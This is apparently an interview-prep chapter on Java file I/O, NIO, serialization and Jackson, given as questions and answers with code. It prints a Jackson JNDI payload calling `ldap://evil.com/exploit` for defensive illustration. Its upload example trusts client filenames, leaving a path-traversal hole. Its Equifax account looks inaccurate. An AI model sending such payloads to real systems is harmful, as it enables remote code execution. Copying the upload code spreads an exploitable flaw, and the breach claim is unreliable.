# Chapter 9: File I/O & Serialization

---

## 📘 Theory Questions

---

**Q: What is the fundamental difference between InputStream/OutputStream and Reader/Writer?**

`InputStream`/`OutputStream` operate on **raw bytes** (8-bit). `Reader`/`Writer` operate on **characters** (16-bit Unicode via charset decoding). Use byte streams for binary data (images, PDFs), character streams for text.

```java
// Byte stream — reads raw bytes
try (FileInputStream fis = new FileInputStream("image.png")) {
    int b;
    while ((b = fis.read()) != -1) { /* process byte */ }
}

// Character stream — reads decoded chars
try (FileReader fr = new FileReader("data.txt")) {
    int c;
    while ((c = fr.read()) != -1) { /* process char */ }
}
```

Internally, `InputStreamReader` bridges from bytes → chars using a `CharsetDecoder`. If you open a UTF-8 file with `FileReader` on a system defaulting to ISO-8859-1, you get garbled text.

⚡ **Follow-up Trap:** "Does FileReader always use UTF-8?" — No. Before Java 18, `FileReader` used the platform default charset. Java 18+ defaults to UTF-8. Always specify charset explicitly: `new InputStreamReader(fis, StandardCharsets.UTF_8)`.

---

**Q: Why do Buffered streams improve I/O performance?**

Each `read()`/`write()` call on an unbuffered stream triggers a **system call** (kernel transition). System calls are expensive (~1-10μs each). `BufferedInputStream` reads a large chunk (default 8192 bytes) into an in-memory buffer in one system call, then serves subsequent `read()` calls from that buffer.

```java
// Without buffer: ~8192 system calls for an 8KB file
try (FileInputStream fis = new FileInputStream("data.bin")) {
    while (fis.read() != -1) { }
}

// With buffer: ~1 system call for an 8KB file
try (BufferedInputStream bis = new BufferedInputStream(new FileInputStream("data.bin"))) {
    while (bis.read() != -1) { }
}
```

The speedup is typically **10–100x** for byte-at-a-time reads. The effect diminishes if you already read in large `byte[]` chunks, since you're already reducing system call count.

💡 **Real-world Insight:** In production, always wrap raw streams in buffered wrappers unless you're using bulk `read(byte[], off, len)` calls. `BufferedWriter` also reduces write system calls and flushes on `close()`.

---

**Q: What are the core abstractions of Java NIO — Channels, Buffers, and Selectors?**

- **Buffer** — A fixed-size container (e.g., `ByteBuffer`) with `position`, `limit`, and `capacity`. You write into it, `flip()`, then read from it.
- **Channel** — A bidirectional conduit for I/O (e.g., `FileChannel`, `SocketChannel`). Reads/writes go through Buffers.
- **Selector** — Multiplexes multiple channels onto a single thread. A channel registers interest in events (READ, WRITE, CONNECT, ACCEPT), and the Selector blocks until at least one channel is ready.

```java
// NIO file read
try (FileChannel channel = FileChannel.open(Path.of("data.txt"), StandardOpenOption.READ)) {
    ByteBuffer buffer = ByteBuffer.allocate(1024);
    while (channel.read(buffer) > 0) {
        buffer.flip();
        while (buffer.hasRemaining()) {
            System.out.print((char) buffer.get());
        }
        buffer.clear();
    }
}
```

⚡ **Follow-up Trap:** "Is FileChannel non-blocking?" — No. `FileChannel` does **not** support non-blocking mode or Selectors. Only `SocketChannel`, `ServerSocketChannel`, and `DatagramChannel` support non-blocking I/O with Selectors.

---

**Q: What does NIO.2 (java.nio.file) bring over classic java.io.File?**

NIO.2 (Java 7+) introduced `Path`, `Files`, and `FileSystem` as replacements for `java.io.File`:

| Feature | `java.io.File` | NIO.2 (`Path` / `Files`) |
|---|---|---|
| Error handling | Returns `false` on failure | Throws descriptive `IOException` |
| Symbolic links | No support | Full support |
| File attributes | Limited (length, lastModified) | Rich (`BasicFileAttributes`, POSIX, ACL) |
| Directory walking | `listFiles()` (array, no stream) | `Files.walk()`, `Files.list()` (lazy streams) |
| Watch service | Not available | `WatchService` for FS events |
| Atomic operations | None | `Files.move()` with `ATOMIC_MOVE` |

```java
Path path = Path.of("/var/log/app.log");
boolean exists = Files.exists(path);
List<String> lines = Files.readAllLines(path, StandardCharsets.UTF_8);
```

💡 **Real-world Insight:** Always prefer NIO.2 in new code. `java.io.File.toPath()` bridges legacy APIs to NIO.2.

---

**Q: How does try-with-resources work for I/O, and what happens if both the body and close() throw exceptions?**

Any object implementing `AutoCloseable` can be declared in the try header. The JVM guarantees `close()` is called in **reverse declaration order**, even if the body throws.

```java
try (
    FileInputStream fis = new FileInputStream("a.txt");   // closed second
    BufferedInputStream bis = new BufferedInputStream(fis) // closed first
) {
    bis.read();
}
```

If the try body throws `ExceptionA` and `close()` throws `ExceptionB`, then `ExceptionA` is the primary exception and `ExceptionB` is **suppressed** — attached via `ExceptionA.addSuppressed(ExceptionB)`. You retrieve it with `getSuppressed()`.

⚡ **Follow-up Trap:** "Can you use try-with-resources with a pre-existing variable?" — Yes, since Java 9: `try (existingReader) { ... }` — the variable must be effectively final.

---

**Q: What is `Serializable` and what role does `serialVersionUID` play?**

`Serializable` is a **marker interface** — no methods. It tells the JVM that an object's state can be converted to a byte stream via `ObjectOutputStream` and restored via `ObjectInputStream`.

`serialVersionUID` is a version stamp. During deserialization, the JVM compares the UID in the stream with the UID in the loaded class. If they differ → `InvalidClassException`.

```java
public class User implements Serializable {
    private static final long serialVersionUID = 1L;
    private String name;
    private int age;
}
```

If you don't declare `serialVersionUID`, the JVM auto-generates one based on class structure (fields, methods, interfaces). Any structural change (even adding a private method) changes the UID, breaking deserialization of old data.

💡 **Real-world Insight:** Always declare `serialVersionUID` explicitly. In large systems, auto-generated UIDs cause mysterious `InvalidClassException` failures during rolling deployments where old and new class versions coexist.

---

**Q: What does the `transient` keyword do in serialization?**

Fields marked `transient` are **excluded** from the serialized byte stream. On deserialization, they receive their type's default value (`null`, `0`, `false`).

```java
public class Session implements Serializable {
    private static final long serialVersionUID = 1L;
    private String userId;
    private transient String authToken;  // not serialized — security sensitive
    private transient int cachedHash;    // not serialized — can be recomputed
}
```

Common uses: passwords, cached values, non-serializable dependencies (DB connections, thread references).

⚡ **Follow-up Trap:** "Can you serialize a transient field anyway?" — Yes, by overriding `writeObject()`/`readObject()` with custom logic. The `transient` keyword only affects **default** serialization.

---

**Q: What is the difference between `Externalizable` and `Serializable`?**

| Aspect | `Serializable` | `Externalizable` |
|---|---|---|
| Methods | None (marker interface) | `writeExternal()`, `readExternal()` |
| Default behavior | Serializes all non-transient fields automatically | Serializes **nothing** unless you code it |
| Constructor | Uses internal JVM mechanism (no constructor call) | Requires public **no-arg constructor** |
| Performance | Slower (reflection-based) | Faster (explicit field writes) |
| Control | Coarse (transient + writeObject) | Full |

```java
public class Product implements Externalizable {
    private String name;
    private double price;

    public Product() { } // required no-arg constructor

    @Override
    public void writeExternal(ObjectOutput out) throws IOException {
        out.writeUTF(name);
        out.writeDouble(price);
    }

    @Override
    public void readExternal(ObjectInput in) throws IOException {
        this.name = in.readUTF();
        this.price = in.readDouble();
    }
}
```

💡 **Real-world Insight:** `Externalizable` is rarely used in modern Java. JSON/Protobuf serialization has replaced most binary serialization use cases. However, `Externalizable` still appears in legacy systems and performance-critical caching layers.

---

**Q: What are the security risks of Java deserialization?**

Deserialization of untrusted data is ranked in the **OWASP Top 10** (A8:2017). An attacker crafts a malicious byte stream that, when deserialized via `ObjectInputStream.readObject()`, triggers a chain of method calls (a "gadget chain") leading to **remote code execution (RCE)**.

Known exploits: Apache Commons Collections gadget chain, Spring framework gadgets, etc.

Key attack vector: `ObjectInputStream` instantiates objects and calls `readObject()`, `readResolve()`, `finalize()`, and any method in the gadget chain — all **before** your code validates the result.

Mitigations:
1. **Never deserialize untrusted data** using `ObjectInputStream`.
2. Use `ObjectInputFilter` (Java 9+) to whitelist allowed classes.
3. Prefer JSON/Protobuf for external data exchange.
4. Remove vulnerable libraries from the classpath.

```java
// Java 9+ deserialization filter
ObjectInputStream ois = new ObjectInputStream(inputStream);
ois.setObjectInputFilter(filterInfo -> {
    Class<?> clazz = filterInfo.serialClass();
    if (clazz != null && !clazz.getName().startsWith("com.myapp.model.")) {
        return ObjectInputFilter.Status.REJECTED;
    }
    return ObjectInputFilter.Status.ALLOWED;
});
```

⚡ **Follow-up Trap:** "Is JSON deserialization safe?" — Not automatically. Jackson polymorphic deserialization (`@JsonTypeInfo` with `defaultTyping`) has had its own RCE vulnerabilities. Always use `activateDefaultTyping` with a whitelist validator.

---

**Q: How does Jackson's `ObjectMapper` work and what are key configuration options?**

`ObjectMapper` is the central class in Jackson for JSON ↔ Java conversion. It uses reflection (or generated code with Afterburner module) to map JSON fields to Java fields/getters/setters.

```java
ObjectMapper mapper = new ObjectMapper();

// Serialization
String json = mapper.writeValueAsString(user);

// Deserialization
User user = mapper.readValue(json, User.class);
```

Key configuration:

```java
ObjectMapper mapper = new ObjectMapper()
    .configure(DeserializationFeature.FAIL_ON_UNKNOWN_PROPERTIES, false)   // ignore extra JSON fields
    .configure(SerializationFeature.WRITE_DATES_AS_TIMESTAMPS, false)      // ISO-8601 dates
    .setSerializationInclusion(JsonInclude.Include.NON_NULL)                // skip null fields
    .registerModule(new JavaTimeModule());                                  // Java 8 date/time support
```

💡 **Real-world Insight:** `ObjectMapper` is **thread-safe** once configured. Create one instance and reuse it. Creating a new `ObjectMapper` per request is a common performance antipattern — initialization involves classpath scanning and is expensive.

---

**Q: What is the difference between Jackson and Gson?**

| Aspect | Jackson | Gson |
|---|---|---|
| Performance | Faster (streaming parser + databind) | Slower |
| Ecosystem | Richer (modules for XML, YAML, CSV, Protobuf) | JSON only |
| Annotations | `@JsonProperty`, `@JsonIgnore`, etc. | `@SerializedName`, `@Expose` |
| Polymorphism | `@JsonTypeInfo` / `@JsonSubTypes` | `RuntimeTypeAdapterFactory` (extra lib) |
| Spring Boot default | Yes | No |
| Streaming API | `JsonParser` / `JsonGenerator` | `JsonReader` / `JsonWriter` |

Gson is simpler for small projects. Jackson dominates enterprise/Spring Boot applications.

---

**Q: How do `Files.walk()` and `Files.list()` differ?**

```java
// Files.list() — immediate children only (depth 1), lazy stream
try (Stream<Path> entries = Files.list(Path.of("/var/log"))) {
    entries.filter(Files::isRegularFile).forEach(System.out::println);
}

// Files.walk() — recursive traversal (depth-first), lazy stream
try (Stream<Path> tree = Files.walk(Path.of("/var/log"), 5)) {
    tree.filter(p -> p.toString().endsWith(".log")).forEach(System.out::println);
}
```

Both return **lazy streams** backed by directory iterators — they don't load the entire tree into memory. Both must be closed (use try-with-resources) to release the underlying `DirectoryStream`.

⚡ **Follow-up Trap:** "Is Files.walk() safe for symlink cycles?" — By default, `Files.walk()` does **not** follow symlinks. If you pass `FileVisitOption.FOLLOW_LINKS`, you risk infinite loops. Use `maxDepth` to bound traversal.

---

**Q: What are memory-mapped files and when should you use them?**

Memory-mapped files use `FileChannel.map()` to map a file region directly into the process's virtual address space. The OS handles paging file data into RAM on demand (**demand paging**).

```java
try (FileChannel channel = FileChannel.open(Path.of("large.dat"), StandardOpenOption.READ)) {
    MappedByteBuffer buffer = channel.map(FileChannel.MapMode.READ_ONLY, 0, channel.size());
    // Access file as if it were a byte array
    while (buffer.hasRemaining()) {
        byte b = buffer.get();
    }
}
```

**Advantages:** No explicit read/write system calls, OS manages caching, multiple processes can share the same mapping.

**Disadvantages:** No explicit control over when data is flushed, `MappedByteBuffer` is not garbage-collectable (unmapping is JVM-internal), not suitable for files larger than `Integer.MAX_VALUE` (~2GB per mapping).

💡 **Real-world Insight:** Kafka uses memory-mapped files extensively for its log segments, achieving near-disk-speed sequential reads with minimal JVM heap usage. Lucene (used by Elasticsearch) also uses mmap for index files.

---

**Q: What is `WatchService` and how does it work?**

`WatchService` (NIO.2) monitors a directory for file system events: `ENTRY_CREATE`, `ENTRY_MODIFY`, `ENTRY_DELETE`.

```java
WatchService watcher = FileSystems.getDefault().newWatchService();
Path dir = Path.of("/var/config");
dir.register(watcher, StandardWatchEventKinds.ENTRY_MODIFY);

while (true) {
    WatchKey key = watcher.take(); // blocks until event
    for (WatchEvent<?> event : key.pollEvents()) {
        Path changed = (Path) event.context();
        System.out.println("Modified: " + changed);
    }
    key.reset(); // must reset to continue receiving events
}
```

On Linux, it uses `inotify`; on macOS, `kqueue`; on Windows, `ReadDirectoryChangesW`. It does **not** watch subdirectories recursively — you must register each directory individually.

⚡ **Follow-up Trap:** "Is WatchService real-time?" — No. Events are batched by the OS and delivered with some delay. On some platforms (macOS), the delay can be several seconds.

---

**Q: What is the difference between `Files.readAllLines()` and `Files.lines()`?**

| Aspect | `Files.readAllLines()` | `Files.lines()` |
|---|---|---|
| Return type | `List<String>` (eager) | `Stream<String>` (lazy) |
| Memory | Loads **entire file** into memory | Reads on-demand |
| Exception | `IOException` (checked) | `UncheckedIOException` at terminal op |
| Must close? | No (reads and closes internally) | **Yes** (wraps an open reader) |

```java
// Eager — fine for small files
List<String> lines = Files.readAllLines(Path.of("small.txt"));

// Lazy — essential for large files
try (Stream<String> stream = Files.lines(Path.of("huge.csv"))) {
    stream.filter(line -> line.contains("ERROR"))
          .limit(100)
          .forEach(System.out::println);
}
```

---

**Q: How does Java NIO compare to traditional IO in terms of performance?**

| Aspect | java.io (Classic) | java.nio |
|---|---|---|
| Model | Stream-oriented (one byte/char at a time) | Block-oriented (buffer chunks) |
| Blocking | Always blocking | Supports non-blocking (sockets) |
| Multiplexing | One thread per connection | Selector: thousands of channels on one thread |
| Zero-copy | Not supported | `FileChannel.transferTo()` uses OS zero-copy |
| Memory-mapped I/O | Not supported | `FileChannel.map()` |

For **file I/O**, NIO's advantage is `FileChannel` with direct buffers and memory-mapped files. For **network I/O**, NIO's Selector model is critical for high-concurrency servers (thousands of connections).

💡 **Real-world Insight:** Netty, the most popular Java network framework, is built on NIO Selectors. However, for simple file operations, `Files.readString()` or `BufferedReader` are simpler and often fast enough.

---

**Q: What is the difference between heap and direct ByteBuffers?**

```java
ByteBuffer heapBuffer = ByteBuffer.allocate(1024);       // backed by byte[] on JVM heap
ByteBuffer directBuffer = ByteBuffer.allocateDirect(1024); // allocated in native memory
```

| Aspect | Heap Buffer | Direct Buffer |
|---|---|---|
| Location | JVM heap | Native (off-heap) memory |
| GC impact | Subject to GC | Not GC'd (freed on `Cleaner` or explicit) |
| I/O performance | Extra copy (heap → native → kernel) | Avoids one copy (native → kernel) |
| Allocation cost | Fast | Slow (system call) |

Direct buffers improve I/O performance for long-lived, large buffers. Heap buffers are appropriate for short-lived, small operations.

⚡ **Follow-up Trap:** "Do direct buffers always improve performance?" — No. For small, short-lived buffers, the allocation cost of direct buffers outweighs the I/O savings. The copy avoided is a `memcpy` between JVM heap and native memory, which is fast for small sizes.

---

**Q: What is `transferTo()` / `transferFrom()` on FileChannel?**

These methods enable **zero-copy** file transfers. The OS moves data directly between file descriptors or between a file and a socket without copying data through user-space buffers.

```java
try (FileChannel source = FileChannel.open(Path.of("source.dat"), StandardOpenOption.READ);
     FileChannel dest = FileChannel.open(Path.of("dest.dat"), StandardOpenOption.WRITE, StandardOpenOption.CREATE)) {
    source.transferTo(0, source.size(), dest);
}
```

On Linux, this uses the `sendfile()` system call. It's significantly faster for large file copies because it avoids two context switches and two buffer copies.

💡 **Real-world Insight:** Web servers like Tomcat and Nginx use zero-copy for serving static files. Kafka uses `transferTo()` to send log segments to consumers, which is a key reason for its high throughput.

---

**Q: How do you handle character encoding properly in Java I/O?**

Always specify charset explicitly. Never rely on platform defaults.

```java
// Reading with explicit charset
try (BufferedReader reader = Files.newBufferedReader(Path.of("data.txt"), StandardCharsets.UTF_8)) {
    String line;
    while ((line = reader.readLine()) != null) { /* process */ }
}

// Writing with explicit charset
try (BufferedWriter writer = Files.newBufferedWriter(
        Path.of("output.txt"), StandardCharsets.UTF_8,
        StandardOpenOption.CREATE, StandardOpenOption.TRUNCATE_EXISTING)) {
    writer.write("Hello, 世界");
}

// Converting bytes ↔ chars
byte[] bytes = "Hello".getBytes(StandardCharsets.UTF_8);
String text = new String(bytes, StandardCharsets.UTF_8);
```

⚡ **Follow-up Trap:** "What's the difference between UTF-8 and UTF-16?" — UTF-8 is variable-length (1–4 bytes per char), ASCII-compatible. UTF-16 uses 2 or 4 bytes. Java's `char` is UTF-16. JSON and REST APIs use UTF-8. Using the wrong encoding silently corrupts multi-byte characters without throwing exceptions.

---

**Q: What are the `readObject()` and `writeObject()` methods used for?**

These are **private** methods you define in a `Serializable` class to customize the default serialization mechanism.

```java
public class Account implements Serializable {
    private static final long serialVersionUID = 1L;
    private String username;
    private transient String password; // excluded from default serialization

    private void writeObject(ObjectOutputStream oos) throws IOException {
        oos.defaultWriteObject();                // serialize non-transient fields
        oos.writeUTF(encrypt(password));          // manually write encrypted password
    }

    private void readObject(ObjectInputStream ois) throws IOException, ClassNotFoundException {
        ois.defaultReadObject();                  // deserialize non-transient fields
        this.password = decrypt(ois.readUTF());   // manually read and decrypt
    }
}
```

The JVM detects these methods via reflection. They must have the exact signature — `private void writeObject(ObjectOutputStream)` and `private void readObject(ObjectInputStream)`.

---

---

## 🔥 Scenario Questions

---

**Q: You serialize an object, then add a new field to the class. Can you deserialize old data?**

**It depends on `serialVersionUID`.**

- **If `serialVersionUID` is explicitly declared and unchanged:** Deserialization succeeds. The new field gets its default value (`null`, `0`, `false`). Removed fields in the stream are silently ignored.
- **If `serialVersionUID` is NOT declared:** The JVM computes it from the class structure. Adding a field changes the computed UID → `InvalidClassException`.

```java
// Version 1 — serialized to file
public class Order implements Serializable {
    private static final long serialVersionUID = 1L;
    private String item;
    private int quantity;
}

// Version 2 — field added, same serialVersionUID
public class Order implements Serializable {
    private static final long serialVersionUID = 1L;
    private String item;
    private int quantity;
    private double discount; // new field — defaults to 0.0 on deserialization of old data
}
```

💡 **Real-world Insight:** In microservices with session replication (e.g., Hazelcast, Redis), rolling deployments require stable `serialVersionUID`. Otherwise, old nodes can't deserialize objects created by new nodes, causing cluster-wide failures.

---

**Q: Your microservice reads a 2GB CSV file. Using `Files.readAllLines()` causes OOM. Fix?**

`Files.readAllLines()` loads the entire file into a `List<String>` — 2GB+ on the heap. Solutions:

**Option 1: Streaming with `Files.lines()` (recommended)**

```java
try (Stream<String> lines = Files.lines(Path.of("huge.csv"), StandardCharsets.UTF_8)) {
    lines.skip(1)  // skip header
         .map(line -> line.split(","))
         .filter(parts -> Double.parseDouble(parts[2]) > 1000.0)
         .forEach(this::processRecord);
}
```

**Option 2: BufferedReader for stateful line-by-line processing**

```java
try (BufferedReader reader = Files.newBufferedReader(Path.of("huge.csv"), StandardCharsets.UTF_8)) {
    String line;
    while ((line = reader.readLine()) != null) {
        processLine(line);
    }
}
```

**Option 3: Memory-mapped file for random access**

```java
try (FileChannel channel = FileChannel.open(Path.of("huge.csv"), StandardOpenOption.READ)) {
    // Map in chunks since MappedByteBuffer max size is ~2GB
    long size = channel.size();
    long position = 0;
    while (position < size) {
        long chunkSize = Math.min(Integer.MAX_VALUE, size - position);
        MappedByteBuffer buffer = channel.map(FileChannel.MapMode.READ_ONLY, position, chunkSize);
        processChunk(buffer);
        position += chunkSize;
    }
}
```

⚡ **Follow-up Trap:** "Does `Files.lines()` buffer internally?" — Yes, it wraps a `BufferedReader`. No need to add your own buffering layer.

---

**Q: Deserialization vulnerability — untrusted data → `ObjectInputStream` → remote code execution. How to prevent?**

This is the classic **Java deserialization attack**. A crafted byte stream triggers gadget chains in libraries like Commons Collections, causing arbitrary command execution.

**Prevention layers:**

```java
// 1. ObjectInputFilter (Java 9+) — whitelist approach
ObjectInputStream ois = new ObjectInputStream(untrustedStream);
ois.setObjectInputFilter(info -> {
    if (info.serialClass() == null) return ObjectInputFilter.Status.UNDECIDED;
    String name = info.serialClass().getName();
    if (name.startsWith("com.myapp.dto.")) return ObjectInputFilter.Status.ALLOWED;
    return ObjectInputFilter.Status.REJECTED;
});

// 2. Global filter (JVM-wide, set via system property)
// -Djdk.serialFilter=com.myapp.dto.*;!*

// 3. Don't use ObjectInputStream for external data at all
// Use Jackson/Protobuf/Avro instead
ObjectMapper mapper = new ObjectMapper();
MyDTO dto = mapper.readValue(jsonInput, MyDTO.class);
```

**Additional measures:**
- Remove vulnerable libraries (commons-collections3, spring-core with unsafe configurations) or upgrade them.
- Use tools like **ysoserial** in your security testing to verify your app isn't vulnerable.
- Apply the principle of least privilege — deserialization code should never run with elevated permissions.

💡 **Real-world Insight:** The 2017 Equifax breach exploited an Apache Struts deserialization vulnerability. The fix was a two-line filter, but it wasn't applied in time. Many organizations now ban `ObjectInputStream` for external-facing endpoints entirely.

---

**Q: `BufferedReader` vs `Files.lines()` for processing a large file — differences?**

```java
// BufferedReader — imperative, explicit resource management
try (BufferedReader br = Files.newBufferedReader(Path.of("log.txt"))) {
    String line;
    while ((line = br.readLine()) != null) {
        if (line.contains("ERROR")) {
            errorCount++;
        }
    }
}

// Files.lines() — functional, stream-based
try (Stream<String> lines = Files.lines(Path.of("log.txt"))) {
    long errorCount = lines.filter(line -> line.contains("ERROR")).count();
}
```

| Aspect | `BufferedReader` | `Files.lines()` |
|---|---|---|
| Style | Imperative (while loop) | Functional (Stream API) |
| Parallelism | Manual | `.parallel()` available (but line ordering lost) |
| Exception handling | Checked `IOException` in loop | `UncheckedIOException` at terminal op |
| Early termination | `break` | `limit()`, `takeWhile()` |
| Underlying impl | Direct | Wraps `BufferedReader` internally |

⚡ **Follow-up Trap:** "Can you parallelize `Files.lines()`?" — Technically yes with `.parallel()`, but it performs poorly because the stream source is a single file reader — it can't split the file efficiently. For true parallel file processing, split the file into chunks or use memory-mapped regions.

---

**Q: `serialVersionUID` not declared. You add a new private method. What happens?**

The auto-generated `serialVersionUID` changes because the JVM computation includes the class name, interfaces, fields, **and methods** (including private ones). Attempting to deserialize data serialized with the old class version throws:

```
java.io.InvalidClassException: com.example.Order;
    local class incompatible: stream classdesc serialVersionUID = 123456789,
    local class serialVersionUID = 987654321
```

This is one of the most common pitfalls with Java serialization. Even seemingly harmless refactors (reordering methods, adding a `toString()` override) can break deserialization.

💡 **Real-world Insight:** IDE inspections (IntelliJ's "Serializable class without serialVersionUID") exist for exactly this reason. Suppress them by always declaring the UID, not by disabling the inspection.

---

**Q: You need to monitor a config directory for changes and hot-reload properties. Implement it.**

```java
public class ConfigWatcher implements Runnable {
    private final Path configDir;
    private final Consumer<Path> reloadCallback;

    public ConfigWatcher(Path configDir, Consumer<Path> reloadCallback) {
        this.configDir = configDir;
        this.reloadCallback = reloadCallback;
    }

    @Override
    public void run() {
        try (WatchService watcher = FileSystems.getDefault().newWatchService()) {
            configDir.register(watcher,
                StandardWatchEventKinds.ENTRY_MODIFY,
                StandardWatchEventKinds.ENTRY_CREATE);

            while (!Thread.currentThread().isInterrupted()) {
                WatchKey key = watcher.take();
                for (WatchEvent<?> event : key.pollEvents()) {
                    if (event.kind() == StandardWatchEventKinds.OVERFLOW) continue;
                    Path changed = configDir.resolve((Path) event.context());
                    if (changed.toString().endsWith(".properties")) {
                        reloadCallback.accept(changed);
                    }
                }
                if (!key.reset()) break; // directory no longer accessible
            }
        } catch (InterruptedException e) {
            Thread.currentThread().interrupt();
        } catch (IOException e) {
            throw new UncheckedIOException(e);
        }
    }
}
```

⚡ **Follow-up Trap:** "Why check for OVERFLOW?" — The OS event buffer has a fixed size. If changes happen faster than you poll, events are dropped and replaced with a single `OVERFLOW` event. You should handle this by doing a full directory re-scan.

---

**Q: Your Jackson deserialization accepts a JSON payload with an unknown `@type` field that instantiates arbitrary classes. How is this dangerous and how do you fix it?**

This is **Jackson polymorphic deserialization RCE**. If `ObjectMapper` is configured with default typing enabled:

```java
// DANGEROUS — allows attacker to specify any class via @type
ObjectMapper mapper = new ObjectMapper();
mapper.enableDefaultTyping(); // DEPRECATED for this reason
```

An attacker sends:
```json
{"@type": "com.sun.rowset.JdbcRowSetImpl", "dataSourceName": "ldap://evil.com/exploit", "autoCommit": true}
```

This triggers JNDI lookup → remote class loading → RCE.

**Fix:**

```java
ObjectMapper mapper = new ObjectMapper();
// Use whitelist-based typing
mapper.activateDefaultTyping(
    BasicPolymorphicTypeValidator.builder()
        .allowIfBaseType("com.myapp.dto.")
        .build(),
    ObjectMapper.DefaultTyping.NON_FINAL
);
```

Or better — avoid default typing entirely. Use explicit `@JsonTypeInfo` on specific fields:

```java
@JsonTypeInfo(use = JsonTypeInfo.Id.NAME, property = "type")
@JsonSubTypes({
    @JsonSubTypes.Type(value = Dog.class, name = "dog"),
    @JsonSubTypes.Type(value = Cat.class, name = "cat")
})
public abstract class Animal { }
```

---

**Q: You need to copy a 10GB file efficiently. What's the best approach in Java?**

Use `FileChannel.transferTo()` for zero-copy transfer:

```java
public static void copyLargeFile(Path source, Path target) throws IOException {
    try (FileChannel src = FileChannel.open(source, StandardOpenOption.READ);
         FileChannel dst = FileChannel.open(target, StandardOpenOption.CREATE,
                 StandardOpenOption.WRITE, StandardOpenOption.TRUNCATE_EXISTING)) {
        long position = 0;
        long remaining = src.size();
        while (remaining > 0) {
            long transferred = src.transferTo(position, remaining, dst);
            position += transferred;
            remaining -= transferred;
        }
    }
}
```

Why the loop? `transferTo()` may transfer fewer bytes than requested (OS-dependent limits, typically 2GB per call on Linux). The loop handles partial transfers.

Alternatively, `Files.copy()` is simpler and uses efficient OS primitives internally:

```java
Files.copy(source, target, StandardCopyOption.REPLACE_EXISTING);
```

💡 **Real-world Insight:** For cross-network copies (e.g., to S3), use chunked multipart uploads with SDK-provided utilities. Local file copy via `transferTo()` saturates disk I/O bandwidth without consuming JVM heap.

---

**Q: Your application writes logs to a file. Multiple threads write concurrently and logs are interleaved/corrupted. Fix?**

File writes from multiple threads are unsafe without synchronization. Options:

**Option 1: `FileChannel` with file locks (cross-process safe)**

```java
try (FileChannel channel = FileChannel.open(Path.of("app.log"),
        StandardOpenOption.WRITE, StandardOpenOption.APPEND, StandardOpenOption.CREATE)) {
    ByteBuffer buffer = ByteBuffer.wrap((message + "\n").getBytes(StandardCharsets.UTF_8));
    try (FileLock lock = channel.lock()) {
        channel.write(buffer);
    }
}
```

**Option 2: Single-writer pattern with a BlockingQueue**

```java
public class AsyncFileLogger implements Runnable {
    private final BlockingQueue<String> queue = new LinkedBlockingQueue<>();
    private final Path logFile;

    public void log(String message) {
        queue.offer(message);  // non-blocking for caller threads
    }

    @Override
    public void run() {
        try (BufferedWriter writer = Files.newBufferedWriter(logFile,
                StandardCharsets.UTF_8, StandardOpenOption.CREATE, StandardOpenOption.APPEND)) {
            while (!Thread.currentThread().isInterrupted()) {
                String msg = queue.take();
                writer.write(msg);
                writer.newLine();
                writer.flush();
            }
        } catch (InterruptedException e) {
            Thread.currentThread().interrupt();
        } catch (IOException e) {
            throw new UncheckedIOException(e);
        }
    }
}
```

💡 **Real-world Insight:** Production systems use logging frameworks (Logback, Log4j2) that handle this internally with async appenders that batch writes to reduce I/O overhead by 5–10x compared to synchronous logging.

---

**Q: You need to read a configuration file that may or may not exist, with fallback defaults. Implement defensively.**

```java
public Map<String, String> loadConfig(Path configPath) {
    Map<String, String> defaults = Map.of(
        "db.host", "localhost",
        "db.port", "5432",
        "db.pool.size", "10"
    );

    if (!Files.exists(configPath)) {
        return new HashMap<>(defaults);
    }

    Map<String, String> config = new HashMap<>(defaults);
    try (Stream<String> lines = Files.lines(configPath, StandardCharsets.UTF_8)) {
        lines.map(String::trim)
             .filter(line -> !line.isEmpty() && !line.startsWith("#"))
             .map(line -> line.split("=", 2))
             .filter(parts -> parts.length == 2)
             .forEach(parts -> config.put(parts[0].trim(), parts[1].trim()));
    } catch (IOException e) {
        // Log warning and return defaults
        System.err.println("Failed to read config: " + e.getMessage());
    }
    return config;
}
```

⚡ **Follow-up Trap:** "Why `split("=", 2)` instead of `split("=")`?" — Values can contain `=` signs (e.g., base64 strings, URLs with query params). Limiting to 2 splits keeps everything after the first `=` as the value.

---

**Q: You're building a file upload API. A user uploads a 500MB file. Your controller reads the entire file into a `byte[]`. What's wrong and how do you fix it?**

Reading the entire file into `byte[]` consumes 500MB of heap per concurrent upload. With 10 concurrent uploads → 5GB heap pressure → OOM or excessive GC pauses.

**Fix: Stream the upload directly to disk**

```java
@PostMapping("/upload")
public ResponseEntity<String> upload(@RequestParam("file") MultipartFile file) throws IOException {
    Path destination = Path.of("/uploads", file.getOriginalFilename());

    // Stream directly to file — constant memory usage regardless of file size
    try (InputStream is = file.getInputStream()) {
        Files.copy(is, destination, StandardCopyOption.REPLACE_EXISTING);
    }

    return ResponseEntity.ok("Uploaded: " + destination.getFileName());
}
```

Configure Spring to use disk-based multipart storage:

```yaml
spring:
  servlet:
    multipart:
      max-file-size: 500MB
      file-size-threshold: 1MB   # files > 1MB stored on disk, not memory
```

💡 **Real-world Insight:** Cloud-native apps typically stream uploads directly to object storage (S3, Azure Blob) using the SDK's streaming API, never touching the local filesystem or holding the file in memory.

---

**Q: You're serializing a class with a field of type `java.sql.Connection`. What happens?**

`java.sql.Connection` does **not** implement `Serializable`. Attempting to serialize an object containing a `Connection` field throws `NotSerializableException` at runtime.

```java
public class DataService implements Serializable {
    private String query;
    private Connection conn; // NOT serializable → exception at runtime
}
```

**Fixes:**
1. Mark the field `transient` and re-establish the connection after deserialization.
2. Override `writeObject`/`readObject` to skip it and reinitialize via `readResolve()`.

```java
public class DataService implements Serializable {
    private static final long serialVersionUID = 1L;
    private String query;
    private transient Connection conn;

    private Object readResolve() {
        this.conn = DataSourceProvider.getConnection();
        return this;
    }
}
```

⚡ **Follow-up Trap:** "What about serializing a `Thread` or `Socket`?" — Same issue. These represent OS resources that cannot be reconstructed from bytes. Always mark them `transient`.

---

**Q: You need to find all `.java` files in a project directory tree that were modified in the last 24 hours. Implement it.**

```java
public List<Path> recentlyModifiedJavaFiles(Path projectRoot) throws IOException {
    Instant cutoff = Instant.now().minus(Duration.ofHours(24));

    try (Stream<Path> walk = Files.walk(projectRoot)) {
        return walk
            .filter(Files::isRegularFile)
            .filter(p -> p.toString().endsWith(".java"))
            .filter(p -> {
                try {
                    return Files.getLastModifiedTime(p).toInstant().isAfter(cutoff);
                } catch (IOException e) {
                    return false;
                }
            })
            .collect(Collectors.toList());
    }
}
```

